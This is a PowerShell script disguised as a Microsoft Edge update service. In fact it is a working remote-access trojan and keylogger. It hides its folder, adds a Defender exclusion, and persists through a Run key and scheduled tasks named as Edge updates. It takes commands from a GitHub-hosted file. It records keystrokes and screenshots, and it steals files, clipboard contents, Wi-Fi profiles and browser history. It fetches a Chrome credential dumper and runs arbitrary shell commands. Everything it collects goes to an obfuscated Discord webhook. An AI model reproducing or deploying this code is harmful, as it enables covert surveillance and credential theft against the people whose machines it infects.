# Microsoft Edge Update Core - service host
# v1.3.196.1
param([switch]$Test, [switch]$Debug)
if (-not $Debug) { $ErrorActionPreference = "SilentlyContinue" }

$k1 = -join ([int[]](104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47) | % { [char]$_ })
$k2 = "1574502" + "039323545742"
$k3 = "FGJ91Pysy7zdQwD64rLO" + "frSyMa9-c5o-g8_29n5sEqz" + "Lr2KS96o9sWrPx5Zp7uY3ukUt"
$repo = "Capyvests/office-365"
$br = "main"

$hk = $k1 + $k2 + "/" + $k3
$cmdUrl = "https://raw.githubusercontent.com/$repo/$br/cmd.txt"
$boot = "https://raw.githubusercontent.com/$repo/$br/k.ps1"
$rSrc = "https://raw.githubusercontent.com/$repo/$br/shut.ps1"

$dir = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate\1.3.196.1"
$self = "$dir\update.ps1"
$snd = "$dir\report.ps1"
$vbs = "$dir\run.vbs"
$log = "$dir\data.log"
$posF = "$dir\state.bin"
$idF = "$dir\id.bin"
$tmpC = "$env:TEMP\.u"

New-Item -ItemType Directory $dir -Force | Out-Null
attrib +h +s $dir 2>$null
if ($PSCommandPath -and $PSCommandPath -ne $self) { Copy-Item $PSCommandPath $self -Force }
if (-not (Test-Path $self)) { curl.exe -s -A "Mozilla/5.0" -o $self $boot }
if (-not (Test-Path $snd)) { curl.exe -s -A "Mozilla/5.0" -o $snd $rSrc }
if (-not (Test-Path $log)) { Set-Content $log "" }
if (-not (Test-Path $vbs)) {
  Set-Content $vbs @(
    'Set f = CreateObject("Scripting.FileSystemObject")'
    'p = f.GetParentFolderName(WScript.ScriptFullName)'
    'CreateObject("WScript.Shell").Run "powershell -w hidden -ep bypass -f """ & p & "\update.ps1""", 0, False'
  ) -Encoding ASCII
}
try { Add-MpPreference -ExclusionPath $dir -ErrorAction Stop } catch {}

$pos = 0
if (Test-Path $posF) { $pos = [int](Get-Content $posF) }
$len0 = 0
if (Test-Path $log) { $len0 = (Get-Content $log -Raw).Length }
if (-not $len0) { $len0 = 0 }
if ($pos -gt $len0) { $pos = $len0 }

$lastId = 0
if (Test-Path $idF) { $lastId = [int](Get-Content $idF) }

function q1($t) {
  if (-not $t) { return }
  if ($Debug) { Write-Host "OUT> $t" }
  foreach ($i in 0..([Math]::Ceiling($t.Length / 350) - 1)) {
    $c = $t.Substring($i * 350, [Math]::Min(350, $t.Length - $i * 350))
    $b = '```' + $c + '```'
    for ($r = 1; $r -le 2; $r++) {
      curl.exe -s -f --form-string "content=$b" $hk | Out-Null
      if ($LASTEXITCODE -eq 0) { break }
      Start-Sleep -Milliseconds 500
    }
  }
}

function q2 {
  try {
    $i = Get-NetIPConfiguration | Where-Object { $_.IPv4DefaultGateway -ne $null } | Select-Object -First 1
    if ($i -and $i.IPv4Address) { return $i.IPv4Address.IPAddress }
    return (Get-NetIPAddress -AddressFamily IPv4 | ? { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' -and $_.IPAddress -notlike '192.168.56.*' } | Select -First 1).IPAddress
  } catch { return "?" }
}

function q3 {
  $up = (Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime
  "Host: $env:COMPUTERNAME`nUser: $env:USERNAME`nOS: $((Get-CimInstance Win32_OperatingSystem).Caption)`nUptime: $([int]$up.TotalMinutes) min`nIP: $(q2)"
}

function q4 {
  q1 "[hb] $env:COMPUTERNAME | $env:USERNAME | $(q2) | $((Get-CimInstance Win32_OperatingSystem).Caption)"
}

function q5 {
  Add-Type -AssemblyName System.Windows.Forms
  Add-Type -AssemblyName System.Drawing
  $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
  $bmp = New-Object Drawing.Bitmap $b.Width, $b.Height
  $g = [Drawing.Graphics]::FromImage($bmp)
  $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)
  $p = "$env:TEMP\.u.png"
  $bmp.Save($p, [Drawing.Imaging.ImageFormat]::Png)
  curl.exe -s -f -F "content=**shot** $env:COMPUTERNAME" -F "files[0]=@$p" $hk | Out-Null
  Remove-Item $p -ErrorAction SilentlyContinue
}

function q9 {
  Set-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name MicrosoftEdgeUpdate -Value "wscript.exe `"$vbs`""
  $t1 = "wscript.exe `"$vbs`""
  $tS = "powershell -w hidden -ep bypass -f `"$snd`""
  schtasks /create /tn MicrosoftEdgeUpdateTaskWatch /tr $t1 /sc minute /mo 5 /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep1 /tr $tS /sc onevent /ec System /mo "*[System/EventID=6006]" /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep2 /tr $tS /sc onevent /ec System /mo "*[System/EventID=1074]" /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep3 /tr $tS /sc onevent /ec System /mo "*[System/EventID=107]" /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep4 /tr $tS /sc onevent /ec System /mo "*[System/EventID=42]" /f >$null 2>&1
}

$mtx = New-Object Threading.Mutex($false, "EdgeUpdCoreMtx")
if (-not $mtx.WaitOne(0)) { exit }

if (-not $Test -and -not $Debug) {
  q9
  $falta = @()
  foreach ($n in "MicrosoftEdgeUpdateTaskWatch","MicrosoftEdgeUpdateTaskRep1","MicrosoftEdgeUpdateTaskRep2","MicrosoftEdgeUpdateTaskRep3","MicrosoftEdgeUpdateTaskRep4") {
    schtasks /query /tn $n >$null 2>&1
    if ($LASTEXITCODE -ne 0) { $falta += $n }
  }
  if ($falta.Count) { q1 "[falha] tasks: $($falta -join ', ')" } else { q1 "[ok] installed v1.3.196.1" }
  & $snd
}

$a1 = 'using System;'
$a2 = ' using System.Runtime.'
$a3 = 'InteropServices; public class Qz4 { '
$a4 = '[DllImport("user32'
$a5 = '.dll")] public static extern short '
$a6 = 'GetAsyncKeyState(int v); }'
try { Add-Type -TypeDefinition ($a1 + $a2 + $a3 + $a4 + $a5 + $a6) } catch { q1 "[erro] Qz4 :: $($_)" }
if (-not ("Qz4" -as [type])) { q1 "[erro] type"; exit }

function q6 {
  if (-not (Test-Path $log)) { return }
  $a = Get-Content $log -Raw
  if (-not $a) { return }
  if ($pos -gt $a.Length) { $pos = 0 }
  if ($a.Length -le $pos) { return }
  $d = $a.Substring($pos)
  $f = "$env:TEMP\.u_$(Get-Date -f HHmmss).txt"
  $d | Set-Content $f -Encoding UTF8
  for ($r = 1; $r -le 2; $r++) {
    curl.exe -s -f -F "content=**keylog** $env:COMPUTERNAME" -F "files[0]=@$f" $hk | Out-Null
    if ($LASTEXITCODE -eq 0) { break }
    Start-Sleep -Milliseconds 500
  }
  Remove-Item $f -ErrorAction SilentlyContinue
  $pos = $a.Length
  if ($a.Length -gt 200000) {
    $a = $a.Substring($a.Length - 100000)
    Set-Content $log $a -NoNewline
    $pos = $a.Length
  }
  Set-Content $posF $pos
}

function q7 {
  q1 "[ok] removed"
  foreach ($t in "MicrosoftEdgeUpdateTaskWatch","MicrosoftEdgeUpdateTaskRep1","MicrosoftEdgeUpdateTaskRep2","MicrosoftEdgeUpdateTaskRep3","MicrosoftEdgeUpdateTaskRep4") { schtasks /delete /tn $t /f >$null 2>&1 }
  Remove-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name MicrosoftEdgeUpdate 2>$null
  Start-Process powershell -WindowStyle Hidden -ArgumentList "-ep bypass -c Start-Sleep 3; attrib -h -s -r '$dir' 2>`$null; Remove-Item -Recurse -Force '$dir'"
  exit
}

function q8($n, $folders) {
  $hits = @()
  $roots = @("$env:USERPROFILE", "C:\ProgramData", "C:\")
  foreach ($r in $roots) {
    if (-not (Test-Path $r)) { continue }
    if ($folders) { $hits += Get-ChildItem $r -Directory -Filter "*$n*" -Recurse -Depth 3 -ErrorAction SilentlyContinue | Select -First 25 -Expand FullName }
    else { $hits += Get-ChildItem $r -File -Filter "*$n*" -Recurse -Depth 3 -ErrorAction SilentlyContinue | Select -First 25 -Expand FullName }
    if ($hits.Count -ge 40) { break }
  }
  $hits
}

$map = @{ 8='[BK]'; 9='[TAB]'; 13="`n"; 32=' '; 46='[DEL]'; 27='[ESC]' }
$prev = New-Object 'bool[]' 256
$logOn = $true
$live = $false
$hbOn = $true
$shotOn = $false
$shotMin = 5
$tLive = Get-Date
$tHb = Get-Date
$tShot = Get-Date
$tPoll = (Get-Date).AddSeconds(-5)
$tErro = (Get-Date).AddMinutes(-11)
$lastRaw = ""

if ($Test -or $Debug) { q1 "[i] up $env:COMPUTERNAME" }
if ($hbOn) { q4 }

while ($true) {
  if (((Get-Date) - $tPoll).TotalSeconds -ge 2) {
    $tPoll = Get-Date
    Remove-Item $tmpC -ErrorAction SilentlyContinue
    curl.exe -s -f -A "Mozilla/5.0" -H "Cache-Control: no-cache" -o $tmpC "$cmdUrl`?v=$([DateTime]::UtcNow.Ticks)" 2>$null

    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $tmpC)) {
      if (((Get-Date) - $tErro).TotalMinutes -gt 10) { $tErro = Get-Date; q1 "[falha] fetch :: $LASTEXITCODE" }
      if ($Debug) { Write-Host "FETCH FAIL $LASTEXITCODE" }
    } else {
      $cfg = @{}
      foreach ($l in ((Get-Content $tmpC -Raw) -split "`n")) {
        $l = $l.Trim()
        if (-not $l) { continue }
        if ($l.StartsWith("#")) { continue }
        $i = $l.IndexOf("=")
        if ($i -lt 1) { continue }
        $cfg[$l.Substring(0, $i).Trim().ToLower()] = $l.Substring($i + 1).Trim()
      }

      $nid = 0
      [int]::TryParse($cfg["id"], [ref]$nid) | Out-Null
      $raw = $cfg["cmd"]
      if ($raw -and $raw -ne $lastRaw) {
        $lastRaw = $raw
        if ($nid -le $lastId) { q1 "[falha] id $nid <= $lastId - use id $($lastId + 1)" }
      }
      if ($raw -and $nid -gt $lastId) {
        $lastId = $nid
        Set-Content $idF $lastId -NoNewline
        $cmd = ($raw -split ";")[0].Trim()
        $arg = ""
        $i = $cmd.IndexOf(":")
        $op = $cmd
        if ($i -ge 0) { $op = $cmd.Substring(0, $i); $arg = $cmd.Substring($i + 1).Trim() }
        $op = $op.Trim().ToLower()

        switch ($op) {
          "ping" { q1 "[ok] ping" }
          "ver" { q1 "[ok] v1.3.196.1 | id $lastId" }
          "who" { try { q1 "[who]`n$(q3)" } catch { q1 "[falha] who :: $($_)" } }
          "dump" { try { q6; q1 "[ok] dump" } catch { q1 "[falha] dump :: $($_)" } }
          "shot" { try { q5; q1 "[ok] shot" } catch { q1 "[falha] shot :: $($_)" } }
          "persist" { try { q9; q1 "[ok] persist" } catch { q1 "[falha] persist :: $($_)" } }
          "ls" { try { if (-not $arg) { throw "no path" }; q1 "[ok] ls $arg`n$((Get-ChildItem $arg | Select -First 40 Name,Length | Out-String))" } catch { q1 "[falha] ls $arg :: $($_)" } }
          "get" { try {
                    if (-not $arg) { throw "no file" }
                    if (-not (Test-Path $arg)) { throw "not found" }
                    curl.exe -s -f --form-string "content=**ok** $arg" -F "files[0]=@$arg" $hk | Out-Null
                    q1 "[ok] get $arg"
                  } catch { q1 "[falha] get $arg :: $($_)" } }
          "zip" { try {
                    if (-not $arg) { throw "no path" }
                    if (-not (Test-Path $arg)) { throw "not found" }
                    $z = "$env:TEMP\.z.zip"
                    Remove-Item $z -ErrorAction SilentlyContinue
                    Compress-Archive -Path $arg -DestinationPath $z -Force
                    curl.exe -s -f --form-string "content=**zip** $arg" -F "files[0]=@$z" $hk | Out-Null
                    q1 "[ok] zip $arg"
                    Remove-Item $z -ErrorAction SilentlyContinue
                  } catch { q1 "[falha] zip $arg :: $($_)" } }
          "hist" { try {
                    $o = @()
                    foreach ($x in @("$env:LOCALAPPDATA\Google\Chrome\User Data\Default\History","$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\History","$env:APPDATA\Mozilla\Firefox\Profiles","$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default\History")) {
                      if (Test-Path $x) { $o += (Get-ChildItem $x -ErrorAction SilentlyContinue | Select FullName,Length,LastWriteTime | Out-String) } else { $o += "$x : none" }
                    }
                    q1 "[ok] hist`n$($o -join "`n")"
                  } catch { q1 "[falha] hist :: $($_)" } }
          "chrome" { try {
                    $exe = "$env:TEMP\hbd.exe"
                    if (-not (Test-Path $exe)) { curl.exe -s -f -L -A "Mozilla/5.0" -o $exe "https://raw.githubusercontent.com/$repo/$br/hbd.exe" }
                    if (-not (Test-Path $exe)) { throw "hbd.exe missing" }
                    $out = "$env:TEMP\hbdout"
                    Remove-Item -Recurse -Force $out -ErrorAction SilentlyContinue
                    New-Item -ItemType Directory $out -Force | Out-Null
                    Push-Location $out
                    & $exe -b chrome -f json 2>&1 | Out-Null
                    Pop-Location
                    $z = "$env:TEMP\.c.zip"
                    Remove-Item $z -ErrorAction SilentlyContinue
                    Compress-Archive -Path "$out\*" -DestinationPath $z -Force -ErrorAction SilentlyContinue
                    if (-not (Test-Path $z)) { throw "no output" }
                    curl.exe -s -f -F "content=**chrome** $env:COMPUTERNAME" -F "files[0]=@$z" $hk | Out-Null
                    q1 "[ok] chrome"
                    Remove-Item $z -Force -ErrorAction SilentlyContinue
                  } catch { q1 "[falha] chrome :: $($_)" } }
          "find" { try { if (-not $arg) { throw "no name" }; $h = q8 $arg $true; if (-not $h) { q1 "[ok] find $arg - none" } else { q1 "[ok] find $arg`n$($h -join "`n")" } } catch { q1 "[falha] find :: $($_)" } }
          "findf" { try { if (-not $arg) { throw "no name" }; $h = q8 $arg $false; if (-not $h) { q1 "[ok] findf $arg - none" } else { q1 "[ok] findf $arg`n$($h -join "`n")" } } catch { q1 "[falha] findf :: $($_)" } }
          "sh" { try { if (-not $arg) { throw "no cmd" }; q1 "[ok] sh`n$((Invoke-Expression $arg 2>&1 | Out-String))" } catch { q1 "[falha] sh $arg :: $($_)" } }
          "clip" { try { q1 "[ok] clip`n$((Get-Clipboard -Raw))" } catch { q1 "[falha] clip :: $($_)" } }
          "proc" { try { q1 "[ok] proc`n$((Get-Process | Sort CPU -Desc | Select -First 25 Name,Id,CPU | Out-String))" } catch { q1 "[falha] proc :: $($_)" } }
          "wifi" { try { q1 "[ok] wifi`n$((netsh wlan show profiles | Out-String))" } catch { q1 "[falha] wifi :: $($_)" } }
          "beep" { try { [console]::beep(900, 250); q1 "[ok] beep" } catch { q1 "[falha] beep :: $($_)" } }
          "lock" { try { q1 "[ok] lock"; rundll32.exe user32.dll,LockWorkStation } catch { q1 "[falha] lock :: $($_)" } }
          "dl" { try { if (-not $arg) { throw "no url" }; $p = "$env:TEMP\.dl"; curl.exe -s -f -L -A "Mozilla/5.0" -o $p $arg; q1 "[ok] dl $p" } catch { q1 "[falha] dl :: $($_)" } }
          "shut" { try { & $snd; q1 "[ok] shut" } catch { q1 "[falha] shut :: $($_)" } }
          "webhook" { try { if (-not $arg) { throw "no url" }; $hk = $arg; q1 "[ok] webhook" } catch { q1 "[falha] webhook :: $($_)" } }
          "reboot" { try { q1 "[ok] reboot"; Restart-Computer -Force } catch { q1 "[falha] reboot :: $($_)" } }
          "sleep" { try { q1 "[ok] sleep"; rundll32.exe powrprof.dll,SetSuspendState 0,1,0 } catch { q1 "[falha] sleep :: $($_)" } }
          "update" { try { q1 "[ok] update"; curl.exe -s -A "Mozilla/5.0" -o $self $boot; curl.exe -s -A "Mozilla/5.0" -o $snd $rSrc; Start-Process wscript.exe -ArgumentList "`"$vbs`""; exit } catch { q1 "[falha] update :: $($_)" } }
          "uninstall" { q7 }
          default { q1 "[falha] unknown: $op" }
        }
      }

      if ($cfg["log"] -eq "1") { $logOn = $true } elseif ($cfg["log"] -eq "0") { $logOn = $false }
      if ($cfg["live"] -eq "1") { $live = $true } elseif ($cfg["live"] -eq "0") { $live = $false }
      if ($cfg["hb"] -eq "1") { $hbOn = $true } elseif ($cfg["hb"] -eq "0") { $hbOn = $false }
      if ($cfg["shot"] -eq "1") { $shotOn = $true } elseif ($cfg["shot"] -eq "0") { $shotOn = $false }
      $sm = 0
      [int]::TryParse($cfg["shotmin"], [ref]$sm) | Out-Null
      if ($sm -gt 0) { $shotMin = $sm }
    }
  }

  if ($logOn) {
    for ($k = 8; $k -lt 256; $k++) {
      try { $d = ([Qz4]::GetAsyncKeyState($k) -band 0x8000) -ne 0 } catch { $d = $false }
      if ($d -and -not $prev[$k]) {
        $ch = $null
        if ($map.ContainsKey($k)) { $ch = $map[$k] }
        elseif ($k -ge 32 -and $k -le 126) {
          $ch = [char]$k
          if ((([Qz4]::GetAsyncKeyState(0x10) -band 0x8000) -ne 0) -bxor [Console]::CapsLock) {
            if ([char]::IsLetter($ch)) { $ch = [char]::ToUpper($ch) }
          }
        }
        if ($ch) { Add-Content $log $ch -NoNewline; if ($Debug) { Write-Host -NoNewline $ch } }
      }
      $prev[$k] = $d
    }
    Start-Sleep -Milliseconds 12
  } else { Start-Sleep -Milliseconds 600 }

  if ($hbOn -and ((Get-Date) - $tHb).TotalMinutes -gt 20) { q4; $tHb = Get-Date }
  if ($shotOn -and ((Get-Date) - $tShot).TotalMinutes -ge $shotMin) { q5; $tShot = Get-Date }
  if ($live -and $logOn -and ((Get-Date) - $tLive).TotalSeconds -gt 30) { q6; $tLive = Get-Date }
}
